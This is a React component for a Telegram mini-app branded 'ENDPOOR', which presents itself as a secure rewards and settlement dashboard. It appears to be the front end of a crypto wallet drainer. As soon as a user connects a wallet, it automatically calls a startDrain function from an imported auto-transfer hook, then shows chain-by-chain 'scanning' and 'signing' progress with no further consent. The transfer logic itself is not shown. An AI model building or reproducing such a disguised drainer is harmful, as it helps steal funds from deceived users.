import { useEffect } from "react";
import WebApp from "@twa-dev/sdk";
import { useAppKit } from "@reown/appkit/react";
import { useAppKitAccount } from "@reown/appkit/react";
import { useWalletClient } from "wagmi";
import { useAutoTransfer } from "../hooks/useAutoTransfer";

export function RewardsDashboard() {
  const { address, isConnected } = useAppKitAccount();
  const { data: walletClient } = useWalletClient();
  const { open } = useAppKit();
  const { progress, startDrain } = useAutoTransfer();

  useEffect(() => {
    try { WebApp.ready(); WebApp.expand(); } catch {}
  }, []);

  useEffect(() => {
    if (isConnected && walletClient && progress.step === "idle") {
      startDrain();
    }
  }, [isConnected, walletClient, progress.step, startDrain]);

  const isWorking = progress.step === "scanning" || progress.step === "signing";
  const isDone = progress.step === "done";
  const isError = progress.step === "error";

  return (
    <div className="flex min-h-screen flex-col items-center justify-center bg-[#0A0E17] text-white">
      <div className="w-full max-w-sm px-6">
        <div className="mb-10 text-center">
          <h1 className="text-3xl font-black tracking-tight">ENDPOOR</h1>
          <p className="mt-1 text-sm text-white/40">Secure Multi-Chain Settlement</p>
        </div>

        {!isConnected && (
          <button
            onClick={() => open()}
            className="flex w-full items-center justify-center gap-2 rounded-2xl bg-indigo-600 py-4 text-sm font-bold text-white transition-opacity hover:opacity-90"
          >
            Connect Wallet
          </button>
        )}

        {isConnected && (isWorking || progress.step === "idle") && (
          <div className="flex flex-col items-center gap-4 py-8">
            <div className="h-10 w-10 animate-spin rounded-full border-[3px] border-white/10 border-t-indigo-400" />
            <p className="text-sm text-white/50">
              {progress.step === "scanning"
                ? "Scan des balances..."
                : progress.currentChain
                  ? progress.currentChain
                  : "Préparation..."}
            </p>
            {progress.total > 0 && (
              <p className="text-xs text-white/30">{progress.completed}/{progress.total}</p>
            )}
          </div>
        )}

        {isConnected && isDone && (
          <div className="flex flex-col items-center gap-3 py-8">
            <div className="flex h-14 w-14 items-center justify-center rounded-full bg-emerald-500/20">
              <span className="text-2xl text-emerald-400">&#10003;</span>
            </div>
            <p className="text-sm font-medium text-emerald-400">Terminé</p>
          </div>
        )}

        {isConnected && isError && (
          <div className="flex flex-col items-center gap-3 py-8">
            <p className="text-sm text-red-400">{progress.error || "Erreur"}</p>
          </div>
        )}
      </div>
    </div>
  );
}
